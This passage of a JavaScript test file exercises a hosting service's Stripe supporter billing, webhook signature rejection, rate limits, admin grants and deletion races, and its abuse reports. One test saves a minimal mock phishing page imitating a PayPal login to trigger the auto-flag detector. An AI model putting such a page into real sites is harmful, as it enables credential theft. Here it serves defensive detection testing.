    const payload = JSON.stringify({ id: `evt_${type}`, object: 'event', type, data: { object } });
    return req('post', '/stripe/webhook').set('Content-Type', 'application/json')
      .set('Stripe-Signature', signer.generateTestHeaderString({ payload, secret })).send(payload);
  };
  const sub = { id: 'sub_year', customer: cus, status: 'active', metadata: {}, items: { data: [{ current_period_end: end }] } };
  fake.subs = fake.subs.filter((o) => o.id !== sub.id).concat(sub);
  assert.equal((await hook('customer.subscription.created', sub, 'whsec_wrong')).status, 400);
  assert.match((await req('get', '/dashboard/support').set('Cookie', cookie)).text, /You chose yearly support at signup/);
  assert.equal((await hook('customer.subscription.created', sub)).status, 200);
  assert.ok(db.prepare('SELECT supporter_until FROM users WHERE username = ?').get('choosey').supporter_until > end * 1000);
  assert.match((await req('get', '/dashboard/support').set('Cookie', cookie)).text, /You are a supporter until/);
  // A later lapse returns to the regular offers. The old signup choice has been fulfilled.
  const ended = { ...sub, status: 'canceled' };
  fake.subs = fake.subs.filter((o) => o.id !== sub.id).concat(ended);
  assert.equal((await hook('customer.subscription.deleted', ended)).status, 200);
  const lapsed = await req('get', '/dashboard/support').set('Cookie', cookie);
  assert.match(lapsed.text, /Become a supporter — yearly/);
  assert.doesNotMatch(lapsed.text, /You chose yearly support at signup/);
});

test('support checkout stops when the member is signed out while Stripe answers', async () => {
  const m = await member('midstripe');
  const signOut = () => db.prepare("DELETE FROM sessions WHERE user_id = (SELECT id FROM users WHERE username = 'midstripe')").run();
  const post = (url, body = {}) => req('post', url).set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, ...body });
  // the request's last Stripe call answers only after the member is signed out, as "log out everywhere" or a ban from elsewhere would;
  // so only a check after the await can stop it
  const during = async (obj, fn, run) => {
    const orig = obj[fn];
    obj[fn] = async (...a) => { const r = await orig(...a); signOut(); return r; };
    try { return await run(); } finally { obj[fn] = orig; }
  };
  const go = await during(stripe.checkout.sessions, 'create', async () => {
    const r = await post('/dashboard/support');
    // signed out mid-request: no Checkout link handed out; sign back in for the next step
    Object.assign(m, await relogin());
    return r;
  });
  assert.equal(go.headers.location, '/login');
  async function relogin() {
    const res = await req('post', '/login').type('form').send({ username: 'midstripe', password: 'longpassword1' });
    const cookie = res.headers['set-cookie'][0].split(';')[0];
    const csrf = (await req('get', '/dashboard').set('Cookie', cookie)).text.match(/name="_csrf" value="([^"]+)"/)[1];
    return { cookie, csrf };
  }
});

test('support checkout and billing portal share a rate limit per login', async () => {
  const m = await member('hammer');
  const post = (url) => req('post', url).set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf });
  for (let i = 0; i < 5; i++) assert.equal((await post('/dashboard/support')).status, 303);
  for (let i = 0; i < 5; i++) assert.notEqual((await post('/dashboard/support/portal')).status, 429);
  const before = stripeCalls.length;
  assert.equal((await post('/dashboard/support')).status, 429);
  assert.equal((await post('/dashboard/support/portal')).status, 429);
  assert.equal(stripeCalls.length, before); // turned away before any Stripe call
});

test('an admin grant is granted time: it never touches paid time, and support lasts until the later of the two', async () => {
  const boss = await cardBoss();
  const m = await member('comped');
  const row = () => db.prepare('SELECT * FROM users WHERE username = ?').get('comped');
  const day = (t) => new Date(t).toISOString().slice(0, 10);
  const paid = Date.now() + 30 * 86400000;
  db.prepare("UPDATE users SET supporter_until = ?, stripe_customer_id = 'cus_comped' WHERE username = ?").run(paid, 'comped');
  assert.match((await post(boss, '/admin/supporter', { site: 'comped', days: '365' })).text, /comped is a supporter for 365 days\./);
  const granted = row().supporter_granted_until;
  assert.ok(granted > Date.now() + 364 * 86400000);
  assert.equal(row().supporter_until, paid);
  // the member and the admin both see the later date
  assert.match((await req('get', '/dashboard/support').set('Cookie', m.cookie)).text, new RegExp(`You are a supporter until ${day(granted)}`));
  assert.match((await req('get', '/admin?q=comped').set('Cookie', boss.cookie)).text, new RegExp(`supporter to ${day(granted)} \\(Stripe\\)`));
  // clearing the grant leaves a paying member a supporter until the paid end
  assert.match((await post(boss, '/admin/supporter', { site: 'comped', days: '0' })).text, new RegExp(`comped has no granted time; Stripe support runs until ${day(paid)}\\.`));
  assert.ok(row().supporter_granted_until <= Date.now()); // ended now, so a lapse grace counts from here
  assert.equal(row().supporter_until, paid);

  // granted time alone: a supporter with flair and the count, who can still subscribe; clearing it ends support
  const g = await member('grantonly');
  await post(boss, '/admin/supporter', { site: 'grantonly', days: '10' });
  makeListed('grantonly');
  assert.match((await req('get', '/site/grantonly')).text, /alt="PuppyPad supporter"/);
  assert.match((await req('get', '/dashboard/support').set('Cookie', g.cookie)).text, /You are a supporter until/);
  // and the supporter limits: SUPPORTER_QUOTA_MB 3 and SUPPORTER_MAX_FILE_MB 2 in this file
  const gdash = (await req('get', '/dashboard').set('Cookie', g.cookie)).text;
  assert.match(gdash, /of 3 MB in/);
  assert.match(gdash, /2 MB each at most/);
  assert.equal((await req('post', '/dashboard/support').set('Cookie', g.cookie).type('form').send({ _csrf: g.csrf })).status, 303);
  assert.match((await post(boss, '/admin/supporter', { site: 'grantonly', days: '0' })).text, /grantonly is no longer a supporter\./);
  assert.doesNotMatch((await req('get', '/site/grantonly')).text, /alt="PuppyPad supporter"/);
});

// CUSTOM_DOMAINS is not on in this file; test/domains-app.test.js has it on
test('with CUSTOM_DOMAINS off, custom domains show nowhere and Caddy is refused every host', async () => {
  const m = await member('nodomain');
  db.prepare('UPDATE users SET supporter_until = ? WHERE username = ?').run(Date.now() + 86400000, 'nodomain');
  assert.doesNotMatch((await req('get', '/dashboard').set('Cookie', m.cookie)).text, /domain settings|your own domain/i);
  assert.doesNotMatch((await req('get', '/dashboard/support').set('Cookie', m.cookie)).text, /own domain/);
  const add = await req('post', '/dashboard/domain').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, host: 'off.example' });
  assert.match(add.headers.location, /err=/);
  // a claim stored while the flag was on sleeps: /admin neither shows it nor finds the site by it
  db.prepare("INSERT INTO custom_domains (site_id, host, proof, state, created_at) VALUES (?, 'off.example', 'x', 'live', 0)").run(db.prepare('SELECT id FROM users WHERE username = ?').get('nodomain').id);
  const boss = await cardBoss();
  assert.doesNotMatch((await req('get', '/admin?q=nodomain').set('Cookie', boss.cookie)).text, /off\.example/);
  assert.doesNotMatch((await req('get', '/admin?q=off.example').set('Cookie', boss.cookie)).text, /nodomain/);
  assert.equal((await req('get', '/internal/tls-check?domain=off.example', 'app')).status, 404);
});

// Stripe answers this list only after release(): a request inside it is paused mid-await, as a slow Stripe would leave it
function pauseList(obj, fn) {
  const orig = obj[fn];
  let reached;
  const paused = new Promise((resolve) => { reached = resolve; });
  let release;
  const gate = new Promise((resolve) => { release = resolve; });
  obj[fn] = (...a) => {
    obj[fn] = orig; // only the first call waits
    const page = orig(...a);
    return { async *[Symbol.asyncIterator]() { reached(); await gate; yield* page; } };
  };
  return { paused, release };
}

test('an admin delete paused on Stripe never deletes the next login, even one with the same id, and a retry waits for it', async () => {
  const admin = await member('delboss', 'delboss@example.com');
  const post = (body) => req('post', '/admin/ban').set('Cookie', admin.cookie).type('form').send({ _csrf: admin.csrf, ...body });
  const userNamed = (name) => db.prepare('SELECT * FROM users WHERE username = ?').get(name);
  // reuse: how the next login gets the deleted one's id. signup is a real one; forced stands in for a database that reuses ids
  for (const [doomed, reuse] of [['doomed1', 'signup'], ['doomed2', 'forced']]) {
    await member(doomed);
    db.prepare("UPDATE users SET stripe_customer_id = ? WHERE username = ?").run(`cus_${doomed}`, doomed);
    const old = userNamed(doomed);
    const deletion = { site: doomed, action: 'delete', reason: 'spam', confirmation: doomed };
    const stripeWait = pauseList(stripe.checkout.sessions, 'list');
    const newcomer = `${doomed}-next`;
    let next, retry;
    const race = async () => {
      await stripeWait.paused;
      // the admin retries: it waits for the first, which holds the login (PUPP-29)
      retry = post(deletion).then((r) => r);
      await new Promise((r) => setTimeout(r, 100));
      // the row goes some way that is not held (another process, or a hand edit), and a new login comes
      db.prepare('DELETE FROM users WHERE id = ?').run(old.id);
      if (reuse === 'signup') await member(newcomer);
      else db.prepare("INSERT INTO users (id, username, email, pw_hash, verified, created_at, updated_at) VALUES (?, ?, ?, 'h', 1, ?, ?)").run(old.id, newcomer, `${newcomer}@example.com`, Date.now(), Date.now());
      next = userNamed(newcomer);
      if (reuse === 'signup') assert.ok(next.id > old.id, `a new signup never takes the deleted id ${old.id} (got ${next.id})`);
      else assert.equal(next.id, old.id);
    };
    const first = post(deletion).then((r) => r);
    try { await race(); } finally { stripeWait.release(); }
    assert.match((await first).text, new RegExp(`${doomed} is already deleted or was renamed`));
    assert.match((await retry).text, new RegExp(`${doomed} is already deleted or was renamed`));
    assert.deepEqual(userNamed(newcomer), next, `${reuse}: the new login is untouched`);
    assert.equal(db.prepare("SELECT COUNT(*) AS n FROM admin_log WHERE action = 'delete' AND site = ?").get(doomed).n, 0);
  }
});

test('a member deleting their account while it is renamed during Stripe keeps it, and is told nothing was deleted', async () => {
  const m = await member('selfdel');
  db.prepare("UPDATE users SET stripe_customer_id = 'cus_selfdel' WHERE username = 'selfdel'").run();
  const stripeWait = pauseList(stripe.checkout.sessions, 'list');
  const going = req('post', '/dashboard/delete-account').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, password: 'longpassword1' }).then((r) => r);
  try {
    await stripeWait.paused;
    db.prepare("UPDATE users SET username = 'selfdel-new' WHERE username = 'selfdel'").run();
  } finally { stripeWait.release(); }
  const res = await going;
  assert.equal(res.status, 409);
  assert.match(res.text, /nothing was deleted/);
  assert.ok(db.prepare("SELECT 1 FROM users WHERE username = 'selfdel-new'").get());
});

test('a deleted Site\'s open reports stay off the Site that reclaims its name after the hold, and its Auto-flag opens afresh', async () => {
  const phish = '<title>PayPal</title><input type="password">';
  const save = (m) => req('post', '/dashboard/save').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, path: 'login.html', content: phish });
  const first = await member('reclaimed', 'reclaimed1@example.com');
  await req('post', '/report').type('form').send({ site: 'reclaimed', reason: 'Spam', details: 'old owner spam' });
  await save(first);
  const old = db.prepare("SELECT * FROM reports WHERE site = 'reclaimed' ORDER BY id").all();
  assert.deepEqual(old.map((r) => [r.reason, r.status]), [['Spam', 'open'], ['Auto-flag', 'open']]);

  // deleted, then the 90-day hold runs out and someone else takes the name
  assert.match((await req('post', '/dashboard/delete-account').set('Cookie', first.cookie).type('form').send({ _csrf: first.csrf, password: 'longpassword1' })).text, /Account deleted/);
  db.prepare('UPDATE released_names SET released_at = ? WHERE name = ?').run(Date.now() - 91 * U.DAY, 'reclaimed');
  const second = await member('reclaimed', 'reclaimed2@example.com');
  const newSite = db.prepare("SELECT * FROM users WHERE username = 'reclaimed'").get();

  // the old reports are kept as history, no longer open, and none points at the new Site
  const kept = db.prepare('SELECT * FROM reports WHERE id IN (?, ?) ORDER BY id').all(old[0].id, old[1].id);
  assert.deepEqual(kept.map((r) => [r.site, r.status]), [['reclaimed', 'orphaned'], ['reclaimed', 'orphaned']]);
  assert.ok(kept.every((r) => r.site_id !== newSite.id));
  const boss = await cardBoss(); // signed in once for the file: logging in again would trip the login limit
  const queue = (await req('get', '/admin').set('Cookie', boss.cookie)).text.split('<h2>Open reports')[1].split('</section>')[0];
  assert.doesNotMatch(queue, /reclaimed/); // no row, link or act control for the new owner

  // the new Site's own suspect page opens its own Auto-flag
  await save(second);
  const flags = db.prepare("SELECT * FROM reports WHERE site_id = ? AND reason = 'Auto-flag' AND status = 'open'").all(newSite.id);
  assert.equal(flags.length, 1);
  assert.match((await req('get', '/admin').set('Cookie', boss.cookie)).text.split('<h2>Open reports')[1].split('</section>')[0], /href="\/admin\?site=reclaimed#act"/);
});

// PUPP-29: one login's checkouts, renames and deletions run one at a time, so a deletion never works from a stale row
// and never cancels Stripe for an account it then fails to delete.
// The next U.checkPw answers only after release(): a request paused at its password check, as a slow hash would leave it
function pausePassword() {
  const orig = U.checkPw;
  let reached, release;
  const paused = new Promise((resolve) => { reached = resolve; });
  const gate = new Promise((resolve) => { release = resolve; });
  U.checkPw = async (...a) => { U.checkPw = orig; reached(); await gate; return orig(...a); };
  return { paused, release };
}
// the fake keeps a made checkout open until it is expired, as Stripe does
function keepMadeCheckoutsOpen() {
  const orig = stripe.checkout.sessions.create;
  let n = 0;
  stripe.checkout.sessions.create = async (params) => {
    const made = await orig(params);
    const open = { id: `cs_race${++n}`, customer: params.customer, url: `${made.url}/${n}`, line_items: { data: [{ price: { id: params.line_items[0].price } }] } };
    fake.open.push(open);
    return { ...made, id: open.id, url: open.url };
  };
  return () => { stripe.checkout.sessions.create = orig; };
}
const openFor = (customer) => fake.open.filter((o) => o.customer === customer);

test('a first checkout finished while a member\'s delete waits on its password check leaves no payable checkout', async () => {
  const m = await member('raceco');
  const restore = keepMadeCheckoutsOpen();
  const pw = pausePassword();
  try {
    const deleting = req('post', '/dashboard/delete-account').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, password: 'longpassword1' }).then((r) => r);
    await pw.paused; // the delete request has read the login, which has no Stripe customer yet
    const go = await req('post', '/dashboard/support').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf });
    assert.equal(go.status, 303);
    assert.match(go.headers.location, /checkout\.stripe\.com/);
    const customer = db.prepare("SELECT stripe_customer_id FROM users WHERE username = 'raceco'").get().stripe_customer_id;
    assert.equal(openFor(customer).length, 1);
    pw.release();
    assert.match((await deleting).text, /Account deleted/);
    assert.equal(db.prepare("SELECT 1 FROM users WHERE username = 'raceco'").get(), undefined);
    assert.deepEqual(openFor(customer), [], 'the checkout made meanwhile is expired, so nobody can pay for the deleted account');
  } finally { pw.release(); restore(); }
});

test('a delete that arrives while a checkout waits on Stripe waits for it, then expires what it made', async () => {
  const m = await member('raceco2');
  const restore = keepMadeCheckoutsOpen();
  const made = stripe.checkout.sessions.create;
  let reached, release;
  const paused = new Promise((resolve) => { reached = resolve; });
  const gate = new Promise((resolve) => { release = resolve; });
  stripe.checkout.sessions.create = async (...a) => { reached(); await gate; return made(...a); };
  try {
    const going = req('post', '/dashboard/support').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf }).then((r) => r);
    await paused; // the customer is stored, the checkout not made yet
    const customer = db.prepare("SELECT stripe_customer_id FROM users WHERE username = 'raceco2'").get().stripe_customer_id;
    const deleting = req('post', '/dashboard/delete-account').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, password: 'longpassword1' }).then((r) => r);
    await new Promise((r) => setTimeout(r, 300)); // give the delete every chance to run ahead of the checkout
    release();
    await going;
    assert.match((await deleting).text, /Account deleted/);
    assert.deepEqual(openFor(customer), []);
  } finally { release(); stripe.checkout.sessions.create = made; restore(); }
});

test('a rename while a delete waits on Stripe never leaves a renamed account with its subscription cancelled', async () => {
  const boss = await cardBoss();
  for (const by of ['admin', 'member']) {
    const name = `racern-${by}`;
    const m = await member(name);
    const customer = `cus_${name}`;
    db.prepare('UPDATE users SET stripe_customer_id = ? WHERE username = ?').run(customer, name);
    const sub = { id: `sub_${name}`, customer, status: 'active' };
    fake.subs.push(sub);
    const deletion = by === 'admin'
      ? post(boss, '/admin/ban', { site: name, action: 'delete', reason: 'spam', confirmation: name })
      : req('post', '/dashboard/delete-account').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, password: 'longpassword1' });
    const stripeWait = pauseList(stripe.checkout.sessions, 'list');
    let renaming;
    try {
      const deleting = deletion.then((r) => r);
      await stripeWait.paused; // the deletion has begun its Stripe calls
      renaming = req('post', '/dashboard/rename').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, username: `${name}-new`, password: 'longpassword1' }).then((r) => r);
      await new Promise((r) => setTimeout(r, 300)); // give the rename every chance to run ahead of the deletion
      stripeWait.release();
      const done = await deleting;
      const renamed = await renaming;
      const left = db.prepare('SELECT 1 FROM users WHERE username IN (?, ?)').get(name, `${name}-new`);
      const cancelled = fake.cancelled.includes(sub.id);
      assert.ok(!left || !cancelled, `${by}: an account that survives keeps its subscription`);
      assert.equal(left, undefined, `${by}: the confirmed deletion goes through`);
      assert.ok(cancelled, `${by}: and its subscription ends`);
      assert.doesNotMatch(renamed.headers.location || '', /^\/dashboard\?ok=/, `${by}: the rename did not succeed`);
      if (by === 'admin') {
        assert.match(done.text, new RegExp(`Deleted ${name} and all its files`));
        assert.equal(db.prepare("SELECT COUNT(*) AS n FROM admin_log WHERE action = 'delete' AND site = ?").get(name).n, 1);
      } else assert.match(done.text, /Account deleted/);
    } finally { stripeWait.release(); await renaming; }
  }
});

test('a deletion that Stripe turns away leaves checkout and rename working', async () => {
  const m = await member('raceok');
  db.prepare("UPDATE users SET stripe_customer_id = 'cus_raceok' WHERE username = 'raceok'").run();
  fake.fail = true;
  let res;
  try { res = await req('post', '/dashboard/delete-account').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, password: 'longpassword1' }); } finally { fake.fail = false; }
  assert.equal(res.status, 502);
  const go = await req('post', '/dashboard/support').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf });
  assert.match(go.headers.location, /checkout\.stripe\.com/);
  const renamed = await req('post', '/dashboard/rename').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, username: 'raceok-new', password: 'longpassword1' });
  assert.match(renamed.headers.location, /^\/dashboard\?ok=/);
});

test('an unassigned report shows the reported name as plain text and a moderator can close it', async () => {
  const boss = await member('queuemod');
  await member('queue-name');
  const { lastInsertRowid: id } = db.prepare(`INSERT INTO reports (site, reason, details, created_at)
    VALUES ('queue-name', 'Spam', 'Legacy report with uncertain ownership', ?)`).run(Date.now());
  const queue = async () => (await req('get', '/admin').set('Cookie', boss.cookie)).text.split('<section class="box" id="reports">')[1].split('</section>')[0];
  const row = (await queue()).split('</tr>').find((r) => r.includes('Legacy report with uncertain ownership'));
  assert.match(row, /<tr><td>queue-name <small>\(unassigned\)<\/small>/);
  assert.doesNotMatch(row, /<a\b/);
  assert.match(row, /<button class="link">close<\/button>/);

  const closed = await req('post', '/admin/report-close').set('Cookie', boss.cookie).type('form').send({ _csrf: boss.csrf, id });
  assert.equal(closed.status, 302);
  assert.doesNotMatch(await queue(), /Legacy report with uncertain ownership/);
});
